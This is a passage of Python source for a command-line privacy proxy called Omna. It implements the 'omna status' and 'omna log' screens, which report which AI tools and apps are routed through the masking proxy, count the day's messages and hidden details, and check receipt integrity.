        return ["encrypted, but the key is GONE from your Keychain.",
                "Masking still works, but stand-ins get new numbers and nothing new is saved.",
                "Start fresh:  `omna forget`", path]
    return [f"{n:,}, NOT ENCRYPTED", "Omna encrypts it the next time it starts." if r["keychain"] else
            "There is no macOS Keychain here, so only the file's permissions protect it. Turn on disk encryption.", path]


def _status_details(a) -> int:
    from . import pdf as _pdf
    from . import report
    from . import ruleset as ruleset_file
    from .engine import engine_version
    from .proxy import __version__
    from .receipts_page import count_words
    from .style import style_for_door

    h = _health(a.port, timeout=5.0)
    if why := _broken(h, a.port):
        return _status_broken(why)
    pol = Policy.load()
    mac = sys.platform == "darwin"
    s = Screen()
    s.topic(f"Omna {__version__}", f"masking engine {engine_version()}")
    _status_around(s, h)
    _status_new(s, h)
    if not h:
        st = pause.state()
        s.bad("Omna is OFF. Nothing is masked." if not st or not st.get("until") else "Omna is paused. Nothing is masked.",
              "Messages go to the AI UNMASKED.", "Turn it on:  `omna start -d`")
    else:
        doors = h.get("doors") or {}
        left = pause.minutes_left()
        if pause.masking_off():
            s.note("Omna is PAUSED. Messages go to the AI UNMASKED.",
                   f"Resumes by itself in {left} min." if left else "Until you resume it in the menu bar.",
                   "Turn it on now:  `omna start -d`")
        else:
            s.ok("Omna is running")
            s.rows([("Address", config.base_url(a.port)),
                    *([("Speed", f"{h['avg_mask_ms_this_run']} ms on average to mask")] if h.get("avg_mask_ms_this_run") else []),
                    ("Coding tools", "covered" if doors.get("api") else "not covered (off)"),
                    ("Browsers, Mac apps" if mac else "Browsers, apps", "covered" if doors.get("system") else "not covered (off)"),
                    ("Apps that ignore the settings", "covered" if doors.get("deep") else
                     f"NOT covered: {h['deep_error']}" if h.get("deep_error") else "not covered (off)")])
            s.ok("Fast masking is ON", "Hides secrets and personal IDs before any AI sees them.")
            _smart_block(s, bool(h.get("smart")), h.get("smart_models") or [], h.get("smart_failed") or {},
                         pol.privacy_filter == "on")

    api, web = style_for_door("api", pol.style).style, style_for_door("system", pol.style).style
    words = {"tokens": "numbered, like [EMAIL_" + "1]", "realistic": "a made-up value that looks real"}
    tc = pol.tool_calls
    both = bool(h and h.get("ocr") and _pdf.available())
    s.topic("How Omna masks")
    s.rows([
        ("Stand-ins", (words[api] + ", everywhere" if api == web else
                       f"in the browser {words[web]}; in coding tools {words[api]}") + ".\nChange:  `omna style`"),
        ("Files", "Text, code, Word, Excel, RTF and ODT are masked."),
        ("Pictures, PDFs", "Private values are blacked out." if both else "They go as they are (Omna can read them only on a Mac)."),
        ("Agent commands", "The stand-ins stay, because Restore on reply is OFF.\nMore:  `omna tool-calls`" if not pol.restore_browser else
                           f"Secrets {'are put back' if tc.get('secrets') else 'stay hidden'}, personal data "
                           f"{'is put back' if tc.get('personal', True) else 'stays hidden'} in commands and files an "
                           "agent writes.\nChange:  `omna tool-calls`")])

    cc = claude_code.status(claude_code.settings_file("user"))
    reg = extension_auth.registered()
    s.topic("Connected")
    tools = [("Claude Code", bool(cc["wired"]), f"settings in {_tilde(Path(cc['file']))}", "omna init")]
    if h:
        last = h.get("extension_last_seen")
        on = bool(last and (time.time() - last) < 120)
        tools.append(("Omna Chrome extension", on,
                      f"version {h.get('extension_version') or '?'}" if on else "Quit Chrome and open it again.", None))
    if shutil.which("aider"):
        why = aider.problem(a.port)
        tools.append(("aider", not why, "" if why in (None, "Not set up.") else why.rstrip("."), "omna enable aider"))
    if shutil.which("codex") or codex.detected():
        # Read the way Codex reads it (finding 8): our address at the top
        # level AND Codex on the built-in openai provider.
        xst = codex.status(codex.settings_file())
        xw = bool(xst["routed"] and xst["base_url"] == f"{config.base_url(a.port)}/v1")
        why = f"it points at {xst['base_url']}" if xst["routed"] else str(xst["problem"])
        tools.append(("Codex", xw, "" if xw else why, "omna enable codex"))
    if continue_dev.detected():
        tools.append(("Continue", bool(continue_dev.status()["wired"]), "", "omna enable continue"))
    for name, on, more, fix in tools:
        rest = more if on else ". ".join(x for x in ("Not connected", more) if x) + (f".  Fix:  `{fix}`" if fix else "")
        s.rows([(name, rest)], width=24, mark="ok" if on else "off")
    if not reg:
        s.under("The link to Chrome is not set up. Run `omna init`, then quit and reopen Chrome.")
    skipping = claude_code.unprotected_sessions(port=a.port) if h and cc["wired"] and not pause.masking_off() else []
    if skipping:
        n, (flag, who) = len(skipping), _skipping_words(skipping)
        s.bad(f"{n} open Claude Code session{' is' if n == 1 else 's are'} NOT masked",
              f"Started with {flag}, which skips the settings that send Claude Code through Omna ({who}).",
              "To fix:", *_skipping_fix(n, a.port))

    r = ruleset_file.summary()
    s.topic("Your lists")
    s.rows([("Never hide", (", ".join(r["never"]) or "empty") + ".  Add:  `omna allow \"WORD\"`"),
            ("Always mask", (", ".join(r["always"]) or "empty") + ".  Add:  `omna mask-always \"WORD\"`"),
            *([("Switched off", ", ".join(CATEGORIES.get(c, c) for c in r["mask_off"]) + ".  See:  `omna categories`")]
              if r["mask_off"] else []),
            ("Rules fingerprint", (r["fingerprint"] or "none (built-in rules only)")
             + ("  (written on every record)" if r["fingerprint"] else ""))])
    _status_lists(s)
    for pat in r["ignored_allowlist"]:
        s.note(f"IGNORED: your Never hide entry {pat!r}",
               f"It matches everything, so it would switch masking off. Take it out of {_tilde(config.ruleset_path())}")
    if r["error"]:
        s.bad(f"PROBLEM: your lists {r['error']}",
              f"Omna still hides private data, but not with your lists. Fix or remove this file: {_tilde(config.ruleset_path())}")

    total, bad = receipts.bad_receipts()
    ok, msg = not bad, receipts.verify()[2] if bad else ""
    todays = _today_receipts()
    p = report.plain([x for x in todays if x.get("door") != "control"], (ok, total))
    s.topic("Records")
    s.under(f"{_count(total, 'record')} on {config.this_computer()}, none changed ✓" if ok else
            # only the stand-in for missing newest records (open item 87): say that, not "number 451 of 450"
            f"{msg[:1].upper()}{msg[1:]}. {_count(total, 'record')} left on {config.this_computer()}." if bad[0][0] > total else
            f"{len(bad)} of {_count(total, 'record')} don't check out (first: number {bad[0][0]}, {msg})")
    if receipts.missed():
        s.under(f"{_count(int(receipts.missed().get('n', 0)), 'record')} could not be written")
    if not pol.reports_enabled:
        s.under("Records are OFF: nothing new is written down.")
    if p["kinds"]:
        s.under("Hidden today, by kind:")
        s.grid([count_words(k, v) for k, v in receipts.details_once(todays).items()])
    else:
        s.under("Nothing was hidden today.")
    s.rows([("Hidden values", "\n".join(_registry_lines()))])
    from . import company
    if company.joined():
        s.topic("Your company")
        _company_facts(s, company.load())
    elif pol.org or pol.dept:
        s.topic("Your company")
        s.rows([("Company", pol.org or "(none)"), ("Department", pol.dept or "(none)"), ("Device", pol.device_id)])

    s.topic("Apps today")
    skips = [app for app in sorted(pol.apps) if pol.app_action(app) == "bypass"]
    if p["tools"]:
        s.rows([(tool, _count(n, "message")) for tool, n in report.messages_by_tool(p)])
    else:
        s.under("None yet.")
    if skips:
        s.under(f"These apps skip Omna, because you said so: {', '.join(skips)}")
    refused: dict[tuple[str, str], int] = {}
    names: set[str] = set()                 # the names `omna bypass app` needs
    for x in todays:
        if x.get("note") == "tls-refused":
            raw, name = clean(x.get("app") or ""), report.app_words(x.get("app"))
            if name:
                names.add(raw)
            key = (raw if name == report.UNNAMED_APP else name or "an unknown app", str(x.get("host") or "?"))
            refused[key] = refused.get(key, 0) + 1
    if refused:
        s.note("Apps that refused Omna today")
        s.rows([(app, f"{_count(c, 'time')}  ({host})") for (app, host), c in sorted(refused.items(), key=lambda kv: -kv[1])])
        s.under("", "The app closed the connection itself before sending. Nothing was sent those times, so nothing leaked.",
                "Most often the app only needs to be closed and opened again: it has not learned Omna's certificate yet.",
                *(["If an app keeps refusing, you can let it skip Omna. Its messages then go to the AI as they are:"] if names else []),
                *(f"    `omna bypass app {_quoted(raw)}`" for raw in sorted(names)))
    s.topic(f"What leaves {config.this_computer()}",
            "Only the masked message, to the AI you already use.", "Your content never reaches Omna.")
    s.show()
    return 0



# ---------------------------------------------------------------- omna status (#41)
# Owner 2026-11-22: "it should be easy to read, very user-friendly ... look
# like Apple, not Windows." One headline, one line per thing that is covered,
# today in plain words, the proof, and a fix next to anything that is off.
# Everything technical stays in `omna status --details`.

# What `_mac_apps_route` calls a connection it cannot find in macOS's list by its device.
# `omna init` covers a VPN added in System Settings, not one that an app brings along.
VPN = "this network (a VPN?)"


def _mac_apps_route() -> tuple[str, bool] | None:
    """(the network service carrying this Mac's internet, does it send AI
    traffic through Omna?) — None when nobody can tell (not a Mac, no internet)."""
    if sys.platform != "darwin":
        return None
    from .mac import netproxy

    try:
        dev = ""
        for family in ([], ["-inet6"]):         # a network may have only the newer kind of address
            r = subprocess.run(["route", "-n", "get", *family, "default"], capture_output=True, text=True, timeout=5)
            for line in r.stdout.splitlines():
                if line.strip().startswith("interface:"):
                    dev = line.split(":", 1)[1].strip()
            if dev:
                break
        order = subprocess.run(["networksetup", "-listnetworkserviceorder"], capture_output=True, text=True, timeout=5).stdout
    except (OSError, subprocess.SubprocessError):
        return None
    if not dev:
        return None                 # no internet right now: nothing goes out, so nothing to warn about
    service = ""
    last = ""
    for line in order.splitlines():
        line = line.strip()
        if line.startswith("(") and ")" in line and "Hardware Port" not in line:
            last = line.split(")", 1)[1].strip().lstrip("*").strip()
        elif "Hardware Port" in line and dev and f"Device: {dev})" in line:
            service = last
    try:
        if not service:         # a VPN: not in that list, so read the setting in force right now
            now = subprocess.run(["scutil", "--proxy"], capture_output=True, text=True, timeout=5).stdout
            return VPN, "ProxyAutoConfigEnable : 1" in now and "/omna/proxy.pac" in now
        url, enabled = netproxy.current_pac(service)
        for _ in range(8):      # just started: off for 2 seconds on purpose (netproxy.call_apps_back)
            if enabled or service not in netproxy.stepped_aside() or pause.masking_off():
                break
            time.sleep(0.5)
            url, enabled = netproxy.current_pac(service)
    except (OSError, subprocess.SubprocessError):
        return None
    return service, bool(enabled and "/omna/proxy.pac" in url)


def _when(ts: str) -> str:
    from datetime import datetime

    try:
        d = datetime.strptime(str(ts), "%Y-%m-%dT%H:%M:%S%z")
    except ValueError:
        return str(ts)[:16]
    return d.strftime("%b %-d, %-I:%M %p")


def _menu_bar_running() -> bool:
    """Is the Omna menu-bar icon running (it ends a Pause by itself)?"""
    r = subprocess.run(["pgrep", "-f", r"/bin/omna menubar$|Contents/MacOS/omna-menubar$"],
                       capture_output=True, text=True)
    return bool(r.stdout.strip())


def _system_door_on() -> None:
    """`omna init` sets up Mac-wide masking, so it also opens that door if it
    was switched off in Omna's settings (#41: status told a client "To fix:
    omna init" and nothing in init turned it back on)."""
    pol = Policy.load()
    if not pol.doors.get("system", True):
        pol.doors["system"] = True
        pol.save()


def _private_details_today(todays: list[dict]) -> int:
    """Every copy the person sent (#41, open item 50) — the same count as the dashboard and the
    daily count: receipts.details_once."""
    # The same count as the menu bar and the exported report (issue 10): report.plain.
    from . import report
    return report.plain(todays, (True, 0))["fields_masked"]


def today_counts() -> tuple[int, int, int]:
    """(messages to AI, blocked by an app that refuses Omna, private details
    hidden) today, from the receipts of every door. `omna status` and the
    menu bar (#44) both show these, so they always agree."""
    from datetime import date

    today = date.today().isoformat()
    todays = [r for r in receipts.tail(0, since=date.today()) if str(r.get("ts", "")).startswith(today) and r.get("door") != "control"]
    refused = sum(1 for r in todays if r.get("note") == "tls-refused")
    seen: set[str] = set()
    msgs = sum(1 for r in todays if _is_message(r) and receipts.new_message(r, seen)) + _chrome_sends_not_seen(todays)
    return msgs, refused, _private_details_today(todays)


CHROME_SEND_WINDOW_S = 20
# A file is attached, then the person types: its send can come minutes later.
CHROME_FILE_TO_SEND_S = 900


def _chrome_sends_not_seen(todays: list[dict]) -> int:
    return len(chrome_messages(todays))


def chrome_messages(todays: list[dict]) -> list[dict]:
    """The Omna for Chrome records that each are one message: a "sent" the
    door did not see, and a file sent with no "sent" record of its own (owner
    item 58). Its Hide, file and Send as-is records around a send are part of
    that send (one message used to count 2 to 3 times). `omna status`,
    the menu bar and the report all count with this."""
    from datetime import datetime

    def at(r):
        try:
            return datetime.strptime(str(r.get("ts")), "%Y-%m-%dT%H:%M:%S%z").timestamp()
        except ValueError:
            return None

    sent: dict[str, list[float]] = {}
    for r in todays:
        if r.get("door") == "chrome" and r.get("kind") == "sent" and (t := at(r)) is not None:
            sent.setdefault(str(r.get("host") or ""), []).append(t)
    for v in sent.values():
        v.sort()
    lone = []
    for r in todays:
        if r.get("door") != "chrome" or r.get("kind") not in ("file", "picture", "not_read"):
            continue
        t, times = at(r), sent.get(str(r.get("host") or ""), [])
        i = bisect.bisect_left(times, (t or 0) - 2)
        if t is not None and (i == len(times) or times[i] > t + CHROME_FILE_TO_SEND_S):
            lone.append(r)
    return chrome_sends_not_seen(todays) + lone


def chrome_sends_not_seen(todays: list[dict]) -> list[dict]:
    """Issue 18: messages sent with Omna for Chrome that never reached this
    computer's door — a Pause (issue 17: Chrome goes straight to the AI),
    Chrome not routed on this network, the door off. Each "sent" record counts
    unless a message from a web browser reached the door within
    CHROME_SEND_WINDOW_S seconds of it (then that receipt already counted it)."""
    from datetime import datetime

    from .system_door import _is_browser

    def at(r):
        try:
            return datetime.strptime(str(r.get("ts")), "%Y-%m-%dT%H:%M:%S%z").timestamp()
        except ValueError:
            return None

    # A receipt is written when the reply ENDS (a long streamed answer: 30 s
    # and more after the send — reviewer 2026-12-06), so the send time is the
    # receipt's time minus how long it took.
    from . import sites

    def site(r):
        s = sites._site(str(r.get("host") or r.get("upstream") or ""))
        return s.name if s is not None else str(r.get("host") or "")

    # Per site (2026-12-09, item 58): a Gemini message at the door must not
    # swallow a ChatGPT send made in the same seconds.
    seen: dict[str, list[float]] = {}
    for r in todays:
        if (r.get("door") in ("system", "deep") and _is_browser(r.get("app"))
                and _is_message(r) and (t := at(r)) is not None):
            seen.setdefault(site(r), []).append(t - (r.get("ms") or 0) / 1000)
    for v in seen.values():
        v.sort()
    out = []
    for r in todays:
        if r.get("door") != "chrome" or r.get("kind") != "sent":
            continue
        t = at(r)
        if t is None:
            continue
        times = seen.get(site(r), [])
        i = bisect.bisect_left(times, t - 2)
        if i == len(times) or times[i] > t + CHROME_SEND_WINDOW_S:
            out.append(r)
    return out


# Background requests apps send on their own — never a message (#53).
_BACKGROUND = re.compile(r"^/v1/code/|^/v1/messages/count_tokens|^/api/hatch/vm/wake")


def _is_message(r: dict) -> bool:
    """A receipt for something the person sent to an AI (#53, owner
    2026-11-23: the count climbed "every second when I have not given any
    input"). Not: the sites' own checks, reports and page loads Omna passes
    through, empty requests, and the background pings listed above."""
    if r.get("door") == "chrome":
        # Omna for Chrome writes a record per Hide click, not per send; the
        # send itself is the door's receipt. Its private details still count
        # (bug list row 5, 2026-11-25: one message showed as 2).
        # Known limit (reviewer 2026-11-25, not fixed): when Chrome's traffic does
        # not pass the Mac-wide door (door off, or "Not connected" on this
        # network), Chrome sends count 0 messages; private details still count.
        return False
    note = str(r.get("note") or "")
    # A WebSocket receipt (101) always records 0 bytes (both doors): it is a chat.
    empty = r.get("bytes_in", 1) == 0 and r.get("status") != 101
    if note == "tls-refused" or note.startswith("passthrough-") or empty or r.get("side"):
        return False
    route = str(r.get("route", "")).split("?", 1)[0]
    host = str(r.get("upstream") or r.get("host") or "")
    from . import sites
    # A site whose send address is known: only a send there is a message, not
    # its own calls (claude.ai ListRecents, Gemini batchexecute).
    s = sites._site(host) if route else None        # an old record with no address: counted as before
    # Not for the API door (Codex signed in with ChatGPT goes to chatgpt.com) or a
    # WebSocket (one receipt when it closes, route "websocket"): those are sends.
    # A route of exactly 80 characters was cut by an older door, its end lost
    # (a claude.ai send with real ids): counted as before.
    if sites.on(host, "chatgpt.com") and route.endswith("/codex/responses"):
        return True             # Codex signed in with ChatGPT, through the Mac-wide door
    if (s is not None and not s.api and s.sends and r.get("door") != "api" and r.get("status") != 101
            and len(route) != 80):
        return sites.sends(host, route) or sites.form_field(host, route) is not None
    # The Claude app's own calls on the API host (/api/…, privacy checks) are
    # not messages; the conversation goes to /v1/messages.
    if route and sites.on(host, "api.anthropic.com") and not re.match(
            r"/v1/(?:messages|complete|chat/completions|sessions/[^/]+/events)", route):
        return False
    return not _BACKGROUND.search(route)


def _skipping_words(sessions: list[dict]) -> tuple[str, str]:
    """Bug 4 (1.20), for both status screens: (the flag as it was typed,
    "process 4242" or "processes 1, 2, 3 and 4 more")."""
    values = {s["sources"] for s in sessions}
    flag = claude_code.SOURCES_FLAG
    if len(values) == 1:
        v = next(iter(values))
        if not v:
            flag += ' ""'
        elif set(v.split(",")) <= {"project", "local"}:
            flag += " " + v
    pids = [str(s["pid"]) for s in sessions]
    more = f" and {len(pids) - 3} more" if len(pids) > 3 else ""
    return flag, f"process{'' if len(pids) == 1 else 'es'} {', '.join(pids[:3])}{more}"


def _skipping_fix(n: int, port: int) -> list[str]:
    return [f"Restart {'it' if n == 1 else 'each one'} like this:",
            f"    `{claude_code.ENV_KEY}={config.base_url(port)} claude`",
            f"Or add user to its {claude_code.SOURCES_FLAG} list."]


def _status_off(a, h: dict | None) -> int:
    """`omna status` while nothing is masked: off, or paused."""
    st = pause.state()
    cc_st = claude_code.status(claude_code.settings_file("user"))
    cc_on = cc_st["wired"]
    at = lambda ts: time.strftime("%-I:%M %p", time.localtime(ts))   # noqa: E731
    s = Screen()
    typed = "What you type goes to AI exactly as you wrote it"
    dead = ["Claude Code will not work until it is back."] if cc_on and not h else []
    start = "Turn it on:  `omna start -d`"
    if st and st.get("until") and (pause.minutes_left() or 0) > 0:
        s.alarm(f"Omna is paused for {pause.minutes_left()} more minutes.", "Nothing is masked.")
        s.under(f"{typed} until then.", *dead)
        # Issue 17: the running service ends a Pause too, not only the menu bar.
        s.under(f"It turns back on by itself at {at(st['until'])}." if h or _menu_bar_running() else
                "It will not turn back on by itself (Omna is not running).")
        start = "Turn it on now:  `omna start -d`"
    elif pause.masking_off():
        # "Until resumed" (row 38): Omna keeps running and forwards as-is.
        s.alarm("Omna is paused until you resume it.", "Nothing is masked.")
        s.under(f"{typed} until then.", *dead)
        start = "Turn it on:  Resume in the menu bar, or  `omna start -d`"
    elif st and st.get("until"):
        s.alarm(f"Omna's pause ended at {at(st['until'])}, but it did not turn back on.", "")
        s.under("Omna is not running, so nothing turned it on.", f"{typed}.")
    else:
        s.alarm("Omna is OFF.", "Nothing is masked.")
        s.under(f"{typed}.")
        if cc_on:
            # `omna stop` blanks Claude Code's own settings, so a chat goes straight
            # to the AI: it works, unmasked. Only a Claude Code still pointing at Omna
            # cannot connect (reviewer F04).
            s.under("Claude Code still works, but unmasked, until Omna is on." if cc_st.get("paused")
                    else "Claude Code will not work until it is on.")
        else:
            # Never set up, or uninstalled: starting alone would leave Claude Code
            # unprotected, so name the step that connects it (F20).
            s.under(f"Omna is not set up on {config.this_computer()} yet. Connect it first:  `omna init`")
    s.say(start)
    _status_footer(s, h)
    s.show()
    return 0


def _status_around(s: Screen, h: dict | None) -> None:
    """Safari or DuckDuckGo, open since before Omna went on (item 77)."""
    from .mac import browsers

    if h and sys.platform == "darwin" and not pause.masking_off() and (apps := browsers.around()):
        s.note(browsers.said(apps), f"Click the O in the menu bar, then \"{browsers.button(apps)}\".")


def _status_new(s: Screen, h: dict | None = None) -> None:
    """A newer Omna is out, or an update stopped half-way and the old version is still masking (item 68)."""
    from . import updatecheck

    old, mine, running = updatecheck.not_finished(h), updatecheck.installed(), (h or {}).get("plugin")
    if old:
        s.note(f"Update not finished. Omna {old} is still running.", f"Omna {mine} is installed. To finish the update, run:",
               f"  `{updatecheck.finish_line()}`")
        return
    its, ours = updatecheck._numbers(running), updatecheck._numbers(mine)
    if its and ours and its > ours:         # an older Omna was put back
        s.note(f"Omna {running} is still running, but {mine} is installed", "To switch:  `omna stop`  then  `omna start -d`")
    new = updatecheck.available()       # open item 55: a small saved file, never the internet
    if new:
        s.note(f"Update available: Omna {new}", f"To update:  `{updatecheck.update_line()}`")


def _status_lists(s: Screen) -> None:
    """A word that was on both lists came off Never hide (item 72): said once."""
    from . import ruleset

    ruleset.in_use()
    for said in ruleset.notes():
        s.note(said)
    ruleset.told()


def _status_footer(s: Screen, h: dict | None) -> None:
    _status_new(s, h)
    _status_lists(s)
    s.say("More detail:  `omna status --details`")


def cmd_status(a) -> int:
    """The client screen (#41, owner 2026-11-22 and 2026-12-25): one topic per
    block, plain words, what is true now first. Never claims protection that
    is not there, every fix true, fits 80 columns."""
    if getattr(a, "details", False):
        return _status_details(a)
    from . import welcome
    from .engine import registry_status

    h = _health(a.port)
    pol = Policy.load()
    if why := _broken(h, a.port):
        return _status_broken(why)
    if not h or pause.masking_off():
        return _status_off(a, h)

    mac = sys.platform == "darwin"
    good: list[str] = []
    wrong: list[tuple[str, str]] = []           # (what, why)
    fixes: list[str] = []
    INIT = "`omna init`" + ("   (asks for your Mac password)" if mac else "")
    if claude_code.status(claude_code.settings_file("user"))["wired"]:
        good.append("Claude Code")
        # Bug 4 (1.20): a session started with `--setting-sources` and no `user`
        # skips the settings that send Claude Code through Omna (claude_code.py).
        skipping = claude_code.unprotected_sessions(port=a.port)
        if skipping:
            n, (flag, who) = len(skipping), _skipping_words(skipping)
            wrong.append((f"{n} Claude Code session{'' if n == 1 else 's'}",
                          f"Started with {flag}, which skips the settings that send Claude Code through Omna. "
                          f"What {'it sends' if n == 1 else 'they send'} is NOT masked ({who})."))
            fixes += _skipping_fix(n, a.port)
    else:
        wrong.append(("Claude Code", "Not set up."))
        fixes.append(INIT)
    last = h.get("extension_last_seen")
    extension = bool(last and (time.time() - last) < 120)
    unsure = False
    if mac:
        route = _mac_apps_route()
        if not (h.get("doors") or {}).get("system"):
            wrong.append(("Mac apps", "Turned off. Desktop AI apps (Claude, ChatGPT) go out unmasked."))
            fixes += [INIT, "`omna stop && omna start -d`"]
        elif route is None:
            unsure = True
        elif not route[1]:
            wrong.append(("Mac apps", f"Not connected on {route[0]}. Desktop AI apps (Claude, ChatGPT) go out unmasked."))
            fixes += [INIT, *(["If this stays: turn the VPN off."] if route[0] == VPN else [])]
        else:
            good.append("Mac apps and browsers")
        from .mac import browsers

        if around := browsers.around():         # item 77: open since before Omna went on
            wrong += [(app, "Open since before Omna went on. Messages there may not be hidden.") for app in around]
            fixes.append(f"Click the O in the menu bar, then \"{browsers.button(around)}\".")
    if h.get("deep_error"):
        for app in pol.deep_apps:
            wrong.append((app, f"Omna cannot check this app yet ({clean(h['deep_error'])}). The rest is not affected."))
            fixes.append(f"`omna capture app {_quoted(app)} --off`")
    if shutil.which("aider"):
        why = aider.problem(a.port)
        good.append("aider") if not why else (wrong.append(("aider", why)), fixes.append("`omna enable aider`"))
    if shutil.which("codex") or codex.detected():
        xst = codex.status(codex.settings_file())
        xw = xst["routed"] and xst["base_url"] == f"{config.base_url(a.port)}/v1"
        good.append("Codex") if xw else (wrong.append(("Codex", "Not set up.")), fixes.append("`omna enable codex`"))
    if continue_dev.detected():
        cw = continue_dev.status()["wired"]
        good.append("Continue") if cw else (wrong.append(("Continue", "Not set up.")), fixes.append("`omna enable continue`"))

    skipped = sorted(n for n, action in pol.apps.items() if action == "bypass")
    skips = [f"Except the apps you let skip Omna: {', '.join(skipped)}"] if skipped else []
    covered = good + (["AI websites in Chrome (by the Omna extension)"] if extension else [])
    s = Screen()
    if not covered:
        s.topic("Omna is running, but nothing is protected yet.")
    elif wrong:
        s.topic(f"Omna is on, but {len(wrong)} thing{' is' if len(wrong) == 1 else 's are'} not protected.")
    else:
        s.topic("Omna is on.")
    if wrong:
        s.bad("Not protected")
        s.rows(wrong, width=19)
        s.under("", "To fix:", *("    " + f for f in dict.fromkeys(fixes)))
        if covered:
            s.ok("Still protected", ", ".join(covered), *skips)
    elif mac and not unsure:
        s.ok("Your whole Mac is protected", "(AI apps, AI websites in your browsers, and coding tools)", *skips)
    elif mac:
        s.ok("Protected", ", ".join(covered), *skips)
    else:
        s.ok("Your coding tools are protected", f"({', '.join(good)})")
    if unsure:
        s.note("Browsers and Mac apps: Omna could not read the network setting", "Is this Mac online? Then look again:  `omna status`")
    if extension:
        s.ok("The Omna Chrome extension is connected", "It also masks inside the chat box, before you press Send.")
    else:
        s.off("The Omna Chrome extension is not connected  (optional)",
              "It also masks inside the chat box, before you press Send.",
              "Already added it? Quit Chrome and open it again.", "Add it here:")
        s.link(welcome.CHROME_LINK)

    msgs, refused, details = today_counts()
    s.topic("Today", f"{_count(msgs, 'message')} went to AI",
            f"{_count(details, 'private detail')} {'was' if details == 1 else 'were'} hidden")
    total, bad = receipts.bad_receipts()
    gap = receipts.missed()
    if not total and not gap and not bad:
        s.under("Proof: nothing yet. Omna writes a record for every message.")
    else:
        s.under(f"Proof: {_count(total, 'record')} on {config.this_computer()}"
                + (", but see below." if bad or gap else ", none changed ✓"))
    if gap:
        n = int(gap.get("n", 0))
        s.note(f"{_count(n, 'record')} could not be written", f"The last time: {_when(gap.get('last', ''))}. Masking still works.",
               f"Check that this file can be written to: {_tilde(config.receipts_path())}")
    if bad and bad[0][0] > total:            # only the newest records are missing (open item 87)
        msg = receipts.verify()[2]
        s.note("Records are missing", f"{msg[:1].upper()}{msg[1:]}. Masking still works.", "See:  `omna log --verify`")
    elif bad:
        s.note(f"{len(bad):,} of {_count(total, 'record')} don't check out",
               f"The first one: {_when(bad[0][1])}. All others do. Masking still works.")
    if not pol.reports_enabled:
        s.note("Records are off", "Nothing new is written down.")

    s.ok("Fast masking is ON", "Hides secrets and personal IDs before any AI sees them.")
    _smart_block(s, bool(h.get("smart")), h.get("smart_models") or [], h.get("smart_failed") or {}, pol.privacy_filter == "on")
    if registry_status().get("at_rest") not in ("encrypted", "empty"):
        s.note(f"Your real values are NOT encrypted on {config.this_computer()}", "See:  `omna status --details`")
    if refused:
        s.topic("Good to know", f"{_count(refused, 'time')} today an app closed its connection before sending.",
                f"Nothing was sent {'that time' if refused == 1 else 'those times'}, so nothing leaked.",
                "Which app, and what to do:  `omna status --details`")
    s.say("Only the masked message goes to the AI you already use.", "Your content never reaches Omna.")
    _status_footer(s, h)
    s.show()
    return 0

def _log_date(text: str) -> date:
    """A ``--since``/``--until`` date (#195): YYYY-MM-DD and nothing else, so
    a typo is refused here with the shape to use, not a traceback later."""
    if not re.fullmatch(r"\d{4}-\d{2}-\d{2}", text):
        raise argparse.ArgumentTypeError(f"not a date: {text!r} (use YYYY-MM-DD, e.g. 2026-12-10)")
    try:
        return date.fromisoformat(text)
    except ValueError:
        raise argparse.ArgumentTypeError(f"not a real date: {text!r} (use YYYY-MM-DD, e.g. 2026-12-10)") from None


def _log_row(r: dict) -> tuple[str, str, str, str]:
    """(app, where it went, what was hidden, "" or "!" for something to notice) in plain words."""
    from . import report
    from .receipts_page import _Book, count_words

    note = str(r.get("note") or "")
    if note in _CONTROL:
        return "Omna", "", _CONTROL[note], "" if note.endswith("resumed") else "!"
    app = "Chrome" if r.get("door") == "chrome" else report.app_words(r.get("app"))
    host = str(r.get("host") or r.get("upstream") or r.get("site") or "")
    if app is None:
        app = "A coding tool" if r.get("door", "api") == "api" else "Unknown app"
    to = report._site_words(host).replace("Anthropic", "Claude") if host else ""
    if note == "tls-refused":
        return app, to, "the app closed the connection, nothing was sent", "!"
    if receipts.was_blocked(r):
        return app, to, "Omna did not send it: " + ("it held a secret Omna could not hide" if note == "secret-not-hidden"
                                                    else "Omna could not check it"), "!"
    what = ", ".join(count_words(k, n) for k, n in sorted((r.get("masked") or {}).items(), key=lambda kv: -kv[1]))
    if note == "websocket-binary-not-masked":
        return app, to, ". ".join(x for x in (what, "NOT masked: data Omna cannot read (voice, for example)") if x), "!"
    if note.startswith("file-not-masked:"):     # something went out unread (#160, finding 7)
        return app, to, ". ".join(x for x in (what, "NOT masked: " + receipts.not_masked_words(note)) if x), "!"
    if r.get("kind") == "sent_as_is":
        return app, to, _Book._as_is_words(r)[0], "!"
    if note.startswith("passthrough"):
        return app, to, ". ".join(x for x in (what, "sent as it is (not a message Omna can read)") if x), ""
    st = int(r.get("status", 200) or 0)
    if r.get("door") != "chrome" and st != 101 and not 200 <= st < 400:
        return app, to, ". ".join(x for x in (what, f"did not get through: {report.why_failed_words(st)}") if x), ""
    return app, to, what or "nothing to hide", ""


_CONTROL = {"protection-paused": "Omna was paused (nothing masked until it is back on)",
            "protection-stopped": "Omna was stopped (nothing masked until it is started)",
            "protection-resumed": "Omna was back on"}


def cmd_log(a) -> int:
    since = getattr(a, "since", None)
    until = getattr(a, "until", None)
    if since is not None and until is not None and since > until:
        return _oops(f"--since {since.isoformat()} is after --until {until.isoformat()}", "Give the earlier date first.")
    s = Screen()
    if a.verify:
        if a.json:
            # Every bad receipt, not just the first (#195): the same list
            # `omna status` uses, in a shape that can be pasted into a report.
            # The exit code matches the text form: 0 intact, 1 broken.
            total, bad = receipts.bad_receipts()
            print(json.dumps({"ok": not bad, "total": total,
                              "bad": [{"line": n, "ts": ts} for n, ts in bad]}))
            return 0 if not bad else 1
        ok, n, msg = receipts.verify()
        if not s.fancy:                     # scripts read this one line
            print(f"{'OK' if ok else 'BROKEN'}: {n} receipts, {msg}")
        elif ok:
            s.ok("No record was changed", f"Omna checked {_count(n, 'record')} on {config.this_computer()}. "
                 "Each one is locked to the one before it, and every lock holds.").show()
        else:
            s.bad("A record was changed or is missing", f"Omna checked {_count(n, 'record')}: {msg}.",
                  "Every bad one:  `omna log --verify --json`").show()
        return 0 if ok else 1
    # With a date window and no explicit -n, show the whole window: guessing
    # -n for one particular day is the problem the window exists to remove.
    # Without a window the default is still the last 20.
    n = a.n if a.n is not None else (0 if since is not None or until is not None else 20)
    rows = receipts.tail(n, since=since, until=until)
    if a.json:
        for r in rows:
            print(json.dumps(r, sort_keys=True))
        return 0
    if not rows:
        s.topic("No records in that time." if since is not None or until is not None else "No records yet.",
                "Omna writes one for every message to an AI.").show()
        return 0
